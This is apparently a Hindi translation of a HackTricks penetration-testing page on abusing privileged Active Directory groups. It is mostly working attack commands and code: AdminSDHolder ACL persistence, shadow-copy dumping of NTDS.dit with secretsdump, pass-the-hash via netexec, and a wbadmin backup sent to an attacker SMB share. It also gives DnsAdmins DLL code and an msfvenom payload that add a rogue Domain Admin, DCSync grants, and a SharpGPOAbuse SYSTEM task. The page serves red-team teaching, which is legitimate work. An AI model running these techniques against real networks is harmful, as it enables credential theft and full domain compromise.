# <span class="translation-source-anchor" id="privileged-groups"></span>विशेषाधिकार प्राप्त समूह

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="well-known-groups-with-administration-privileges"></span>प्रशासनिक विशेषाधिकारों वाले जाने-माने समूह

- **व्यवस्थापक**
- **डोमेन व्यवस्थापक**
- **एंटरप्राइज़ व्यवस्थापक**

## <span class="translation-source-anchor" id="account-operators"></span>खाता ऑपरेटर

इस समूह को डोमेन पर ऐसे खाते और समूह बनाने का अधिकार है जो व्यवस्थापक नहीं हैं। इसके अतिरिक्त, यह डोमेन नियंत्रक (DC) पर स्थानीय लॉगिन की अनुमति देता है।

इस समूह के सदस्यों की पहचान करने के लिए, निम्न कमांड चलाया जाता है:

```bash
Get-NetGroupMember -Identity "Account Operators" -Recurse
```

नए उपयोगकर्ता जोड़ने की अनुमति है, साथ ही DC पर स्थानीय लॉगिन की भी।<sup>[[1]](#references)</sup>

खाता प्रबंधन से स्थानीय व्यवस्थापक पहुँच तक पहुँचने का एक सशर्त मार्ग है **एक सामान्य समूह जिसे कंप्यूटर का LAPS पासवर्ड पढ़ने के लिए सौंपा गया हो**। उस विशिष्ट समूह के लिए प्रभावी सदस्यता-लेखन अधिकारों की जाँच करें—यह भी देखें कि वह संरक्षित है या नहीं, और क्या कोई नया या नियंत्रित खाता वास्तव में उसमें शामिल हो सकता है। लक्ष्य कंप्यूटर की LAPS पढ़ने की अनुमति जाँचने से पहले खाते का टोकन रीफ़्रेश करें। एन्क्रिप्टेड Windows LAPS के लिए, डायरेक्टरी पढ़ने की अनुमति और पासवर्ड डिक्रिप्ट करने का अधिकार अलग-अलग आवश्यकताएँ हैं; केवल समूह की सदस्यता या Account Operators की सदस्यता से इनमें से किसी की पुष्टि नहीं होती। देखें [Microsoft के Account Operators का दायरा](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups) और [Windows LAPS का प्रत्यायोजन](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory)।

## <span class="translation-source-anchor" id="adminsdholder-group"></span>AdminSDHolder समूह

**AdminSDHolder** समूह की एक्सेस कंट्रोल लिस्ट (ACL) महत्वपूर्ण है, क्योंकि यह Active Directory के सभी "संरक्षित समूहों" के लिए अनुमतियाँ निर्धारित करती है, जिनमें उच्च-विशेषाधिकार वाले समूह भी शामिल हैं। यह तंत्र अनधिकृत बदलावों को रोककर इन समूहों की सुरक्षा सुनिश्चित करता है।

हमलावर **AdminSDHolder** समूह की ACL में बदलाव करके इसका फ़ायदा उठा सकता है और किसी सामान्य उपयोगकर्ता को पूर्ण अनुमतियाँ दे सकता है। इससे उस उपयोगकर्ता को सभी संरक्षित समूहों पर पूरा नियंत्रण मिल जाएगा। यदि इस उपयोगकर्ता की अनुमतियाँ बदली या हटाई जाती हैं, तो सिस्टम की बनावट के कारण वे एक घंटे के भीतर अपने आप फिर से लागू हो जाएँगी।<sup>[[14]](#references)</sup>

Windows Server के हालिया दस्तावेज़ों में अब भी कई अंतर्निहित ऑपरेटर समूहों को **संरक्षित** ऑब्जेक्ट माना गया है (`Account Operators`, `Backup Operators`, `Print Operators`, `Server Operators`, `Domain Admins`, `Enterprise Admins`, `Key Admins`, `Enterprise Key Admins`, आदि)। **SDProp** प्रक्रिया डिफ़ॉल्ट रूप से हर 60 मिनट में **PDC Emulator** पर चलती है, `adminCount=1` सेट करती है और संरक्षित ऑब्जेक्ट पर इनहेरिटेंस अक्षम करती है। यह पर्सिस्टेंस के लिए भी उपयोगी है और उन पुराने विशेषाधिकार-प्राप्त उपयोगकर्ताओं का पता लगाने के लिए भी, जिन्हें संरक्षित समूह से हटाया गया था, लेकिन जिनकी नॉन-इनहेरिटिंग ACL अब भी बनी हुई है।<sup>[[12]](#references)</sup>

सदस्यों की समीक्षा करने और अनुमतियाँ बदलने के कमांड में शामिल हैं:

```bash
Get-NetGroupMember -Identity "AdminSDHolder" -Recurse
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=testlab,DC=local' -PrincipalIdentity matt -Rights All
Get-ObjectAcl -SamAccountName "Domain Admins" -ResolveGUIDs | ?{$_.IdentityReference -match 'spotless'}
```

```powershell
# Hunt users/groups that still have adminCount=1
Get-ADObject -LDAPFilter '(adminCount=1)' -Properties adminCount,distinguishedName |
  Select-Object distinguishedName
```

पुनर्स्थापना प्रक्रिया को तेज़ करने के लिए एक स्क्रिप्ट उपलब्ध है: [Invoke-ADSDPropagation.ps1](https://github.com/edemilliere/ADSI/blob/master/Invoke-ADSDPropagation.ps1).

अधिक जानकारी के लिए [ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence) पर जाएँ।<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ad-recycle-bin"></span>AD रीसायकल बिन

हटाए गए ऑब्जेक्ट की दृश्यता प्रभावी डायरेक्टरी अनुमतियों से नियंत्रित होती है; केवल समूह का नाम यह साबित नहीं करता कि मौजूदा पहचान किसी ऑब्जेक्ट को सूचीबद्ध या पुनर्स्थापित कर सकती है। पूर्ण पुनर्स्थापना के लिए, हटाने से पहले AD रीसायकल बिन सक्षम होना चाहिए; साथ ही, पुनर्स्थापना के लिए नामकरण-संदर्भ के मूल पर Reanimate-Tombstones, नाम बदलने के अधिकार और गंतव्य कंटेनर पर CREATE_CHILD की भी आवश्यकता होती है। [Microsoft की रीसायकल बिन संबंधी मार्गदर्शिका](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) और [हटाए गए ऑब्जेक्ट को वापस लाने के प्राधिकरण नियम](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004) इन शर्तों में अंतर स्पष्ट करते हैं। हटाए गए ऑब्जेक्ट को पढ़ने की पहुँच वाली अधिकृत पहचान उन रिकॉर्ड की जाँच कर सकती है जिनसे संवेदनशील जानकारी उजागर हो सकती है:

```bash
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
```

यह **पिछले विशेषाधिकार पथों को पुनः प्राप्त करने** में उपयोगी है। हटाए गए ऑब्जेक्ट अब भी `lastKnownParent`, `memberOf`, `sIDHistory`, `adminCount`, पुराने SPN या हटाए गए विशेषाधिकार-प्राप्त समूह का DN उजागर कर सकते हैं, जिसे बाद में कोई अन्य ऑपरेटर पुनर्स्थापित कर सकता है।

ऑब्जेक्ट के हटाई गई अवस्था में रहने पर, एप्लिकेशन-निर्धारित एट्रिब्यूट में पुरानी क्रेडेंशियल सामग्री भी बनी रह सकती है। इसे अलग समीक्षा-सूत्र मानें: मौजूदा पहचान को हटाए गए ऑब्जेक्ट की गणना करने **और** उस एट्रिब्यूट को पढ़ने की अनुमति होनी चाहिए, मान उपयोग योग्य क्रेडेंशियल होना चाहिए और कोई सक्रिय प्रिंसिपल उसे स्वीकार करने वाला होना चाहिए। समूह सदस्यता या हटाए गए खाते का नाम अकेले इनमें से किसी भी चरण को साबित नहीं करता; नियमित गणना के दौरान क्रेडेंशियल मानों को प्रिंट करने से बचें। [Microsoft का रीसायकल बिन दस्तावेज़](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) हटाए जाने के बाद एट्रिब्यूट के सुरक्षित रहने का वर्णन करता है।

```powershell
Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects `
  -Properties samAccountName,lastKnownParent,memberOf,sIDHistory,adminCount,servicePrincipalName |
  Select-Object samAccountName,lastKnownParent,adminCount,sIDHistory,servicePrincipalName
```

### <span class="translation-source-anchor" id="reanimating-a-deleted-account-through-delegated-acls"></span>प्रतिनिधिकृत ACL के ज़रिए हटाए गए खाते को पुनर्जीवित करना

किसी ACL टूल का हटाए गए खाते के लिए `WRITE` परिणाम एक संकेत है, इस बात का प्रमाण नहीं कि हटाए जाने से संबंधित सभी अनुमतियाँ प्रभावी हैं।<sup>[[18]](#references)</sup> हटाए गए ऑब्जेक्ट के ACL और `lastKnownParent` की सीधे जाँच करें; BloodHound पथों में हटाए गए ऑब्जेक्ट के ACL छूट सकते हैं।<sup>[[19]](#references)</sup> पुनर्स्थापित खाते में उसका पासवर्ड हैश बना रह सकता है, लेकिन उसे पुनर्स्थापित करने से पासवर्ड उजागर नहीं होता और न ही पासवर्ड रीसेट करने के अधिकार मिलते हैं। प्रमाणीकरण के लिए अब भी एक मान्य क्रेडेंशियल आवश्यक है।<sup>[[19]](#references)</sup>

Linux से छिपे हुए हटाए गए खातों की गणना करने और रीएनिमेशन अधिकार की पुष्टि करने के लिए, पुनर्चक्रित ऑब्जेक्ट और निष्क्रिय लिंक वाले LDAP नियंत्रणों के साथ `bloodyAD` का उपयोग करें। फिर चुने गए खाते को उसके `sAMAccountName` के ज़रिए पुनर्स्थापित करें। उदाहरण में दिए गए डोमेन, होस्ट और पहचान को जाँचे जा रहे परिवेश के अनुसार बदलें; बदलाव करने से पहले लक्ष्य DN और `lastKnownParent` की पुष्टि करें।<sup>[[19]](#references)</sup>

```bash
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get writable
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get object 'DC=example,DC=local' --attr nTSecurityDescriptor --resolve-sd | grep -i Reanimate-Tombstones
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get search -c 1.2.840.113556.1.4.2064 -c 1.2.840.113556.1.4.2065 --base 'CN=Deleted Objects,DC=example,DC=local' --filter '(sAMAccountName=*)' --attr sAMAccountName,lastKnownParent,objectSid
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' set restore target.user
```

### <span class="translation-source-anchor" id="domain-controller-access"></span>डोमेन कंट्रोलर तक पहुँच

DC पर फ़ाइलों तक पहुँच प्रतिबंधित है, जब तक कि उपयोगकर्ता `Server Operators` समूह का हिस्सा न हो; इस समूह की सदस्यता से पहुँच का स्तर बदल जाता है।

### <span class="translation-source-anchor" id="privilege-escalation"></span>विशेषाधिकारों में वृद्धि

Sysinternals के `PsService` या `sc` का उपयोग करके सेवा अनुमतियों की जाँच और उनमें बदलाव किया जा सकता है। उदाहरण के लिए, `Server Operators` समूह का कुछ सेवाओं पर पूर्ण नियंत्रण होता है, जिससे मनमाने कमांड चलाना और विशेषाधिकार बढ़ाना संभव हो जाता है:<sup>[[1]](#references)</sup>

```cmd
C:\> .\PsService.exe security AppReadiness
```

यह कमांड दिखाता है कि `Server Operators` के पास पूरी पहुँच है, जिससे वे उन्नत विशेषाधिकार पाने के लिए सेवाओं में बदलाव कर सकते हैं।

## <span class="translation-source-anchor" id="backup-operators"></span>बैकअप ऑपरेटर

`Backup Operators` की सदस्यता, होस्ट पर `SeBackupPrivilege` और `SeRestorePrivilege` प्रदान कर सकती है, जो उसकी स्थानीय नीति और लॉगऑन सत्र पर निर्भर करता है। `whoami /groups` और `whoami /priv` से **कमांड चलाने वाली प्रक्रिया का प्रभावी टोकन** जाँचें: केवल सदस्यता से यह साबित नहीं होता कि `SeBackupPrivilege` मौजूद और सक्षम है। यदि विशेषाधिकार मौजूद है, लेकिन अक्षम है, तो उसे उस टोकन में सक्षम किया जा सकता है; यदि वह अनुपस्थित है या हटा दिया गया है, तो ये बैकअप कार्रवाइयाँ उसका उपयोग नहीं कर सकतीं। `SeBackupPrivilege`, बैकअप-सक्षम API के ज़रिये सुरक्षित **पठन** की सुविधा देता है (उदाहरण के लिए, `FILE_FLAG_BACKUP_SEMANTICS` या `robocopy /B`); `SeRestorePrivilege` पुनर्स्थापना/लेखन कार्रवाइयों के लिए एक अलग विशेषाधिकार है। सामान्य डायरेक्टरी सूचीकरण और कॉपी करने में बैकअप सिमैंटिक्स का उपयोग होना आवश्यक नहीं है।<sup>[[1]](#references)</sup>

समूह के सदस्यों की सूची देखने के लिए, यह चलाएँ:

```bash
Get-NetGroupMember -Identity "Backup Operators" -Recurse
```

### <span class="translation-source-anchor" id="local-attack"></span>स्थानीय हमला

जिस होस्ट पर प्रभावी टोकन में `SeBackupPrivilege` हो, वहाँ बैकअप-सक्षम निम्नलिखित कॉपी से किसी सुरक्षित फ़ाइल को पढ़ा जा सकता है:

1. ज़रूरी लाइब्रेरी आयात करें:

```bash
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

2. यदि विशेषाधिकार मौजूद है, लेकिन अक्षम है, तो उसे सक्षम करें और इस प्रक्रिया में उसकी स्थिति सत्यापित करें:

```bash
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

3. किसी प्रतिबंधित डायरेक्टरी से फ़ाइल कॉपी करें, उदाहरण के लिए:

```bash
dir C:\Users\Administrator\
Copy-FileSeBackupPrivilege C:\Users\Administrator\report.pdf c:\temp\x.pdf -Overwrite
```

### <span class="translation-source-anchor" id="ad-attack"></span>AD हमला

`NTDS.dit` **डोमेन कंट्रोलर (DC)** पर Active Directory का डेटाबेस है। इस तरीके के लिए DC पर उपयुक्त टोकन और डेटाबेस वाले वॉल्यूम तक पहुँच आवश्यक है; किसी अन्य स्थान पर Backup Operators की सदस्यता से किसी खास DC तक पहुँच नहीं मिलती। चलता हुआ डेटाबेस आम तौर पर लॉक होता है, इसलिए उसे कॉपी करने से पहले किसी सुलभ शैडो कॉपी या अन्य बैकअप सुविधा का उपयोग करें। शैडो कॉपी बनाना या उसे उपलब्ध कराना भी होस्ट के VSS कॉन्फ़िगरेशन और कॉलर के अधिकारों पर निर्भर करता है। नीचे दिए गए उदाहरण में मान लिया गया है कि DC, `NTDS.dit` को `C:` ड्राइव पर `\Windows\NTDS` में रखता है; यदि ऐसा नहीं है, तो वॉल्यूम और पथ समायोजित करें।

#### <span class="translation-source-anchor" id="using-diskshadowexe"></span>diskshadow.exe का उपयोग

1. यदि अनुमति हो, तो DC की `C:` ड्राइव की शैडो कॉपी बनाएँ और उसे `F:` के रूप में उपलब्ध कराएँ:

```cmd
diskshadow.exe
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context clientaccessible
begin backup
add volume C: alias cdrive
create
expose %cdrive% F:
end backup
exit
```

2. शैडो कॉपी से `NTDS.dit` कॉपी करें:

```cmd
mkdir C:\Tools
Copy-FileSeBackupPrivilege F:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

वैकल्पिक रूप से, फ़ाइल कॉपी करने के लिए `robocopy` का उपयोग करें:

```cmd
robocopy /B F:\Windows\NTDS C:\Tools ntds.dit
```

3. ऑफ़लाइन निष्कर्षण के लिए DC की `SYSTEM` हाइव सहेजें। `SAM` सदस्य सिस्टम पर स्थानीय खातों का डेटाबेस है; DC की `SAM` हाइव, `NTDS.dit` का विकल्प नहीं है और न ही डोमेन Administrator हैश का स्रोत:

```cmd
reg save HKLM\SYSTEM C:\Tools\SYSTEM.SAV
```

4. `ntds.dit` और `SYSTEM.SAV` को विश्लेषण होस्ट पर स्थानांतरित करें और डोमेन खातों के हैश निकालें। सदस्य सिस्टम से सहेजी गई `SAM` हाइव और उससे मेल खाती `SYSTEM` हाइव से इसके बजाय स्थानीय खातों के हैश मिलते हैं:

```shell-session
secretsdump.py -ntds ntds.dit -system SYSTEM.SAV LOCAL
```

5. यदि `NTDS.dit` से **डोमेन** Administrator हैश प्राप्त किया गया है, तो डोमेन प्रमाणीकरण के लिए इसकी जाँच की जा सकती है। `SAM.SAV` से प्राप्त स्थानीय Administrator हैश एक अलग क्रेडेंशियल है और इससे डोमेन Administrator के रूप में प्रमाणीकरण नहीं होता।<sup>[[11]](#references)</sup>

```bash
# Use the recovered domain Administrator NT hash to authenticate without the cleartext password
netexec winrm <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> -x "whoami"

# Or execute via SMB using an exec method
netexec smb <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> --exec-method smbexec -x cmd
```

#### <span class="translation-source-anchor" id="using-wbadminexe"></span>wbadmin.exe का उपयोग करना

1. हमलावर मशीन पर SMB सर्वर के लिए NTFS फ़ाइल सिस्टम सेट अप करें और लक्ष्य मशीन पर SMB क्रेडेंशियल कैश करें।
2. सिस्टम बैकअप और `NTDS.dit` निकालने के लिए `wbadmin.exe` का उपयोग करें:
   ```cmd
   net use X: \\<AttackIP>\sharename /user:smbuser password
   echo "Y" | wbadmin start backup -backuptarget:\\<AttackIP>\sharename -include:c:\windows\ntds
   wbadmin get versions
   echo "Y" | wbadmin start recovery -version:<date-time> -itemtype:file -items:c:\windows\ntds\ntds.dit -recoverytarget:C:\ -notrestoreacl
   ```

व्यावहारिक प्रदर्शन के लिए, [IPPSEC के साथ डेमो वीडियो](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610s) देखें।

## DnsAdmins

**DnsAdmins** समूह के सदस्य अपने विशेषाधिकारों का दुरुपयोग करके DNS सर्वर पर SYSTEM विशेषाधिकारों के साथ कोई भी DLL लोड कर सकते हैं। DNS सर्वर अक्सर डोमेन कंट्रोलर पर होस्ट किए जाते हैं। यह क्षमता बड़े पैमाने पर दुरुपयोग की संभावना पैदा करती है।

DnsAdmins समूह के सदस्यों की सूची देखने के लिए, यह चलाएँ:

```bash
Get-NetGroupMember -Identity "DnsAdmins" -Recurse
```

### <span class="translation-source-anchor" id="execute-arbitrary-dll-cve202140469"></span>मनमाना DLL निष्पादित करना (CVE‑2021‑40469)

> [!NOTE]
> यह भेद्यता DNS सेवा (आमतौर पर DCs के भीतर) में SYSTEM विशेषाधिकारों के साथ मनमाना कोड निष्पादित करने देती है। इस समस्या को 2021 में ठीक किया गया था।

सदस्य इन जैसे कमांड का उपयोग करके DNS सर्वर से कोई भी DLL (स्थानीय रूप से या रिमोट शेयर से) लोड करवा सकते हैं:

```bash
dnscmd [dc.computername] /config /serverlevelplugindll c:\path\to\DNSAdmin-DLL.dll
dnscmd [dc.computername] /config /serverlevelplugindll \\1.2.3.4\share\DNSAdmin-DLL.dll
An attacker could modify the DLL to add a user to the Domain Admins group or execute other commands with SYSTEM privileges. Example DLL modification and msfvenom usage:

# If dnscmd is not installed run from aprivileged PowerShell session:
Install-WindowsFeature -Name RSAT-DNS-Server -IncludeManagementTools
```

```c
// Modify DLL to add user
DWORD WINAPI DnsPluginInitialize(PVOID pDnsAllocateFunction, PVOID pDnsFreeFunction)
{
    system("C:\\Windows\\System32\\net.exe user Hacker T0T4llyrAndOm... /add /domain");
    system("C:\\Windows\\System32\\net.exe group \"Domain Admins\" Hacker /add /domain");
}
```

```bash
// Generate DLL with msfvenom
msfvenom -p windows/x64/exec cmd='net group "domain admins" <username> /add /domain' -f dll -o adduser.dll
```

DLL लोड करने के लिए DNS सेवा को फिर से शुरू करना आवश्यक है (इसके लिए अतिरिक्त अनुमतियों की आवश्यकता हो सकती है):

```csharp
sc.exe \\dc01 stop dns
sc.exe \\dc01 start dns
```

इस हमले के तरीके के बारे में अधिक जानकारी के लिए, ired.team देखें।

#### Mimilib.dll

कमांड निष्पादन के लिए mimilib.dll का उपयोग करना भी संभव है; इसे विशिष्ट कमांड या रिवर्स शेल निष्पादित करने के लिए संशोधित किया जा सकता है। अधिक जानकारी के लिए [यह पोस्ट देखें](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html)।<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="wpad-record-for-mitm"></span>MitM के लिए WPAD रिकॉर्ड

वैश्विक क्वेरी ब्लॉक सूची को अक्षम करने के बाद WPAD रिकॉर्ड बनाकर DnsAdmins DNS रिकॉर्ड में बदलाव कर सकते हैं और Man-in-the-Middle (MitM) हमले कर सकते हैं। नेटवर्क ट्रैफ़िक को स्पूफ करने और कैप्चर करने के लिए Responder या Inveigh जैसे टूल का उपयोग किया जा सकता है।

### <span class="translation-source-anchor" id="event-log-readers"></span>इवेंट लॉग पाठक
सदस्य इवेंट लॉग तक पहुँच सकते हैं और उनमें संभावित रूप से संवेदनशील जानकारी पा सकते हैं, जैसे सादे टेक्स्ट में पासवर्ड या कमांड निष्पादन का विवरण:

```bash
# Get members and search logs for sensitive information
Get-NetGroupMember -Identity "Event Log Readers" -Recurse
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'}
```

## <span class="translation-source-anchor" id="exchange-windows-permissions"></span>Exchange Windows अनुमतियाँ

यह समूह डोमेन ऑब्जेक्ट पर DACL में बदलाव कर सकता है, जिससे संभावित रूप से DCSync विशेषाधिकार मिल सकते हैं। इस समूह का दुरुपयोग करके विशेषाधिकार बढ़ाने की तकनीकों का विवरण Exchange-AD-Privesc GitHub रिपॉज़िटरी में दिया गया है।

```bash
# List members
Get-NetGroupMember -Identity "Exchange Windows Permissions" -Recurse
```

यदि आप इस समूह के सदस्य के रूप में कार्य कर सकते हैं, तो इसका पारंपरिक दुरुपयोग हमलावर-नियंत्रित प्रिंसिपल को [DCSync](dcsync.md) के लिए आवश्यक प्रतिकृति अधिकार देना है:

```bash
Add-DomainObjectAcl -TargetIdentity "DC=testlab,DC=local" -PrincipalIdentity attacker -Rights DCSync
Get-ObjectAcl -DistinguishedName "DC=testlab,DC=local" -ResolveGUIDs | ?{$_.IdentityReference -match 'attacker'}
```

ऐतिहासिक रूप से, **PrivExchange** ने मेलबॉक्स तक पहुँच, बाध्य Exchange प्रमाणीकरण और LDAP रिले को जोड़कर इसी अधिकार तक पहुँच बनाई। भले ही उस रिले मार्ग को रोकने के उपाय किए गए हों, `Exchange Windows Permissions` की सीधी सदस्यता या Exchange सर्वर पर नियंत्रण, डोमेन प्रतिकृति अधिकार हासिल करने का अब भी एक अत्यंत मूल्यवान रास्ता है।

## <span class="translation-source-anchor" id="hyper-v-administrators"></span>Hyper-V प्रशासक

Hyper-V Administrators को Hyper-V तक पूर्ण पहुँच होती है, जिसका दुरुपयोग करके वर्चुअलाइज़ किए गए Domain Controllers पर नियंत्रण पाया जा सकता है। इसमें चालू DCs का क्लोन बनाना और NTDS.dit फ़ाइल से NTLM हैश निकालना शामिल है।

### <span class="translation-source-anchor" id="exploitation-example"></span>शोषण का उदाहरण

व्यावहारिक दुरुपयोग आमतौर पर पुराने होस्ट-स्तरीय LPE तरीकों के बजाय **DC डिस्क/चेकपॉइंट तक ऑफ़लाइन पहुँच** होता है। Hyper-V होस्ट तक पहुँच होने पर, कोई ऑपरेटर वर्चुअलाइज़्ड Domain Controller का चेकपॉइंट बना सकता है या उसे एक्सपोर्ट कर सकता है, VHDX माउंट कर सकता है और गेस्ट के भीतर LSASS को छुए बिना `NTDS.dit`, `SYSTEM` और अन्य गोपनीय जानकारी निकाल सकता है:

```bash
# Host-side enumeration
Get-VM
Get-VHD -VMId <vm-guid>

# After exporting or checkpointing the DC, mount the disk read-only
Mount-VHD -Path 'C:\HyperV\Virtual Hard Disks\DC01.vhdx' -ReadOnly
```

इसके बाद, `Backup Operators` की कार्यप्रणाली का उपयोग करके `Windows\NTDS\ntds.dit` और रजिस्ट्री हाइव को ऑफ़लाइन कॉपी करें। संबंधित बैकअप-फ़ाइल कार्यप्रणाली:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

## <span class="translation-source-anchor" id="group-policy-creators-owners"></span>समूह नीति निर्माता स्वामी	

यह समूह सदस्यों को डोमेन में Group Policy बनाने की अनुमति देता है। हालाँकि, इसके सदस्य उपयोगकर्ताओं या समूहों पर समूह नीतियाँ लागू नहीं कर सकते और न ही मौजूदा GPO संपादित कर सकते हैं।

महत्त्वपूर्ण बात यह है कि **निर्माता नए GPO का स्वामी बन जाता है** और आमतौर पर उसे बाद में संपादित करने के लिए पर्याप्त अधिकार मिल जाते हैं। इसका मतलब है कि यह समूह तब उपयोगी है, जब आप इनमें से कोई काम कर सकते हों:

- एक दुर्भावनापूर्ण GPO बनाएँ और किसी एडमिन को उसे लक्षित OU/डोमेन से लिंक करने के लिए राज़ी करें
- अपने बनाए ऐसे GPO को संपादित करें जो पहले से किसी उपयोगी स्थान से लिंक हो
- GPO लिंक करने का अधिकार देने वाले किसी अन्य प्रत्यायोजित अधिकार का दुरुपयोग करें, जबकि यह समूह आपको संपादन का अधिकार देता है

व्यावहारिक दुरुपयोग में आमतौर पर SYSVOL-समर्थित नीति फ़ाइलों के ज़रिए **Immediate Task**, **स्टार्टअप स्क्रिप्ट**, **स्थानीय एडमिन सदस्यता** या **उपयोगकर्ता अधिकार असाइनमेंट** में बदलाव करना शामिल होता है।<sup>[[3]](#references)[[4]](#references)[[13]](#references)[[16]](#references)</sup>

```bash
# Example with SharpGPOAbuse: add an immediate task that executes as SYSTEM
SharpGPOAbuse.exe --AddImmediateTask --TaskName "HT-Task" --Author TESTLAB\\Administrator --Command "cmd.exe" --Arguments "/c whoami > C:\\Windows\\Temp\\gpo.txt" --GPOName "Security Update"
```

यदि GPO को `SYSVOL` के ज़रिए मैन्युअल रूप से संपादित कर रहे हैं, तो याद रखें कि केवल बदलाव करना पर्याप्त नहीं है: `versionNumber`, `GPT.ini` और कभी-कभी `gPCMachineExtensionNames` को भी अपडेट करना होगा, वरना क्लाइंट नीति रिफ़्रेश को अनदेखा कर देंगे।<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="organization-management"></span>संगठन प्रबंधन

जिन परिवेशों में **Microsoft Exchange** तैनात है, वहाँ **Organization Management** नामक एक विशेष समूह के पास महत्त्वपूर्ण क्षमताएँ होती हैं। इस समूह को **डोमेन के सभी उपयोगकर्ताओं के मेलबॉक्स तक पहुँचने** का विशेषाधिकार प्राप्त है और यह **'Microsoft Exchange Security Groups' पर पूर्ण नियंत्रण** रखता है। यह एक Organizational Unit (OU) है। इस नियंत्रण में **`Exchange Windows Permissions`** समूह भी शामिल है, जिसका उपयोग विशेषाधिकार बढ़ाने के लिए किया जा सकता है।

### <span class="translation-source-anchor" id="privilege-exploitation-and-commands"></span>विशेषाधिकारों का दुरुपयोग और कमांड

#### <span class="translation-source-anchor" id="print-operators"></span>प्रिंट ऑपरेटर

**Print Operators** समूह के सदस्यों को कई विशेषाधिकार प्राप्त होते हैं, जिनमें **`SeLoadDriverPrivilege`** भी शामिल है। इससे वे **Domain Controller पर स्थानीय रूप से लॉग इन** कर सकते हैं, उसे बंद कर सकते हैं और प्रिंटर प्रबंधित कर सकते हैं। इन विशेषाधिकारों का दुरुपयोग करने के लिए, खासकर यदि **`SeLoadDriverPrivilege`** बिना उन्नत संदर्भ में दिखाई न दे, तो User Account Control (UAC) को बायपास करना आवश्यक है।<sup>[[1]](#references)</sup>

इस समूह के सदस्यों की सूची देखने के लिए, निम्नलिखित PowerShell कमांड का उपयोग करें:

```bash
Get-NetGroupMember -Identity "Print Operators" -Recurse
```

Domain Controller पर यह समूह ख़तरनाक है, क्योंकि डिफ़ॉल्ट Domain Controller Policy **`SeLoadDriverPrivilege`** को `Print Operators` को देती है। यदि आप इस समूह के किसी सदस्य के लिए उन्नत टोकन प्राप्त कर लेते हैं, तो आप विशेषाधिकार सक्षम कर सकते हैं और हस्ताक्षरित, लेकिन कमज़ोरियों वाला ड्राइवर लोड करके पहुँच सकते हैं kernel/SYSTEM तक।<sup>[[2]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)[[17]](#references)</sup> टोकन प्रबंधन के विवरण के लिए [Access Tokens](../windows-local-privilege-escalation/access-tokens.md) देखें।

#### <span class="translation-source-anchor" id="remote-desktop-users"></span>रिमोट डेस्कटॉप उपयोगकर्ता

इस समूह के सदस्यों को रिमोट डेस्कटॉप प्रोटोकॉल (RDP) के ज़रिए पीसी तक पहुँच दी जाती है। इन सदस्यों की गणना करने के लिए PowerShell कमांड उपलब्ध हैं:

```bash
Get-NetGroupMember -Identity "Remote Desktop Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Desktop Users"
```

RDP का दुरुपयोग करने के बारे में अधिक जानकारी विशेष पेंटेस्टिंग संसाधनों में मिल सकती है।

#### <span class="translation-source-anchor" id="remote-management-users"></span>रिमोट प्रबंधन उपयोगकर्ता

सदस्य **Windows Remote Management (WinRM)** के ज़रिए पीसी तक पहुँच सकते हैं। इन सदस्यों की गणना इस प्रकार की जाती है:

```bash
Get-NetGroupMember -Identity "Remote Management Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Management Users"
```

**WinRM** से जुड़ी शोषण तकनीकों के लिए विशिष्ट दस्तावेज़ देखें।

#### <span class="translation-source-anchor" id="server-operators"></span>सर्वर ऑपरेटर

इस समूह को डोमेन कंट्रोलर पर विभिन्न कॉन्फ़िगरेशन करने की अनुमतियाँ प्राप्त हैं, जिनमें बैकअप और पुनर्स्थापना विशेषाधिकार, सिस्टम का समय बदलना और सिस्टम बंद करना शामिल है।<sup>[[1]](#references)</sup> सदस्यों की गणना के लिए यह कमांड दिया गया है:

```bash
Get-NetGroupMember -Identity "Server Operators" -Recurse
```

डोमेन कंट्रोलर पर, `Server Operators` को आम तौर पर **सेवाओं को फिर से कॉन्फ़िगर करने या शुरू/बंद करने** के लिए पर्याप्त अधिकार विरासत में मिलते हैं और डिफ़ॉल्ट DC नीति के तहत `SeBackupPrivilege`/`SeRestorePrivilege` भी मिलते हैं। व्यवहार में, इससे वे **सेवा-नियंत्रण के दुरुपयोग** और **NTDS निष्कर्षण** के बीच एक कड़ी बन जाते हैं:

```cmd
sc.exe \\dc01 query
sc.exe \\dc01 qc <service>
.\PsService.exe security <service>
```

